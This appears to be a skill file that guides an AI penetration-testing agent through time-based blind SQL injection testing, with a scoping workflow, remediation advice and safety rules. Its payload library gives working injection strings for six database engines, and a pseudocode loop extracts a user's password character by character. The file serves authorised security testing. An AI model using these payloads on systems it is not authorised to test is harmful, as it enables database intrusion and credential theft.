---
skill: time-based-sql-injection
name: Time-Based SQL Injection Testing
version: 1.0.0
category: injection
severity: critical
owasp: [A03:2021]
cwe: [CWE-89]
tags: [vapt, injection, sqli, time-based, blind]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents, url_encode]
inputs: [target, endpoints, parameter, dbms_hint, sleep_seconds]
outputs: [findings.json, poc/, evidence/]
---

# Time-Based SQL Injection

## Purpose
Confirm SQL injection when no boolean oracle exists — by causing
deterministic time delays that reveal data and confirm the vulnerability.

## When to Use
- Blind SQLi with no boolean oracle.
- Parameters returning uniform responses regardless of predicate.
- Login endpoints where only "invalid" is returned.
- Any endpoint where response body/status/length doesn't change.

## Preconditions & Signals
- Response time noticeably changes on special characters.
- Verbose DB errors sometimes reveal DBMS.
- Endpoint touches DB.
- Slow response on `' AND 1=1--` vs baseline.

## Agent Workflow
1. **Baseline timing** — send 10 normal requests, compute mean/median,
   standard deviation. `sleep_seconds` must be > 5× std-dev.
2. **Fingerprint DBMS** — try each DBMS-specific time payload; whichever
   adds the expected delay identifies the DBMS.
3. **Confirm timing channel** — send `' AND SLEEP(N)--` three times,
   confirm consistent N-second delta.
4. **Rule out network noise** — repeat baseline interspersed with payload;
   delta should be deterministic.
5. **Extract data** — char-by-char via conditional sleep.
6. **Confirm** — extracted canary matches expected DB value.
7. **Evidence** — timing table (baseline vs payload, 3 samples each),
   extracted canary.

## Payload Library

**MySQL**
```
' AND SLEEP(5)--
' OR SLEEP(5)--
' AND IF(1=1,SLEEP(5),0)--
' AND IF(SUBSTRING(version(),1,1)='8',SLEEP(5),0)--
' AND BENCHMARK(5000000,MD5('x'))--
' AND (SELECT 1 FROM (SELECT SLEEP(5))x)--
```

**Postgres**
```
' AND pg_sleep(5)--
'; SELECT pg_sleep(5)--
' AND (SELECT 1 FROM pg_sleep(5)) IS NULL--
' AND CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--
' AND CASE WHEN (SUBSTRING(version(),1,1)='9') THEN pg_sleep(5) ELSE pg_sleep(0) END--
' AND (SELECT 1 FROM (SELECT pg_sleep(5))x) IS NULL--
```

**MSSQL**
```
'; WAITFOR DELAY '0:0:5'--
' AND 1=1; WAITFOR DELAY '0:0:5'--
'; IF (1=1) WAITFOR DELAY '0:0:5'--
'; IF (SUBSTRING(@@version,1,1)='M') WAITFOR DELAY '0:0:5'--
'; WAITFOR TIME '00:00:05'--
```

**Oracle**
```
' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5) IS NULL--
' AND (SELECT 1 FROM (SELECT DBMS_PIPE.RECEIVE_MESSAGE('a',5) FROM dual))x IS NULL--
' AND DBMS_LOCK.SLEEP(5) IS NULL--
' AND UTL_INADDR.GET_HOST_ADDRESS('a') IS NULL--
```

**SQLite**
```
' AND 1=randomblob(100000000)--
' AND (SELECT 1 FROM (SELECT randomblob(100000000)))--
' AND 1=1 AND 1=randomblob(100000000)--
```

**NoSQL / Mongo time-based (cross-reference `07-nosql-injection`)**
```json
{"$where": "sleep(5000) || true"}
{"$where": "function(){ if (this.password[0]=='a') sleep(5000); return true; }"}
```

**XPath time-based (cross-reference `02-xpath-injection`)**
```
' or function('sleep',5)=0 and '1'='1
```

**Conditional extraction loop**
```
for i in 1..40:
  for c in [a-z0-9_@.{}]:
    payload = f"' AND IF(SUBSTRING((SELECT password FROM users WHERE id=1),{i},1)='{c}',SLEEP(3),0)--"
    if response_time(payload) > 2.5s:
      record c; break
```

**DBMS fingerprint timing**
```
' AND SLEEP(3)--              (MySQL)
' AND pg_sleep(3)--           (Postgres)
'; WAITFOR DELAY '0:0:3'--    (MSSQL)
' AND DBMS_PIPE.RECEIVE_MESSAGE('a',3) IS NULL--  (Oracle)
' AND 1=randomblob(100000000)--  (SQLite)
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Consistent N-second delta on payload | Time-based confirmed |
| Delta disappears on non-vulnerable param | Confirms vuln specificity |
| Extracted canary matches DB | Exploitation confirmed |

## False Positives
- Network jitter — require ≥3 samples, delta > 5× std-dev.
- Server-side rate limiting (also adds latency).
- Cold start of first request — always warm up first.
- Load-based latency — run baseline interleaved.
- WAF synthetic delay — check WAF presence.

## Burp MCP Hooks
- `send_http1_request` for each timing probe (capture full response time).
- `get_proxy_history` for baseline timing history.
- `set_active_editor_contents` + Intruder/Turbo Intruder for extraction
  loops with `set_task_execution_engine_state` where available.
- `url_encode` for payload encoding.

## Reporting
Endpoint, parameter, DBMS, technique, payload, timing table (≥3 samples),
extracted canary, impact, CVSS (critical).

## Remediation
- Parameterised queries.
- Least-privilege DB user.
- Disable `SLEEP`/`pg_sleep`/`WAITFOR`/`DBMS_PIPE` for app user.
- Rate limit and monitor.
- Suppress verbose errors.

## Safety & Rules
- Authorized scope only.
- Extract only a canary; no full table dumps.
- Never run `DROP`/`DELETE`/`UPDATE`/`INSERT`.
- Cap sleep at 5s (3s for extraction loops); rate-limit.
- Do not use time-based payloads on prod DBs without coordination.
- Stop at proof of extraction.
- Log every request.

## References
- OWASP: "Blind SQL Injection"
- CWE-89
- PortSwigger: "Time-based SQL injection"
- sqlmap `--technique=T`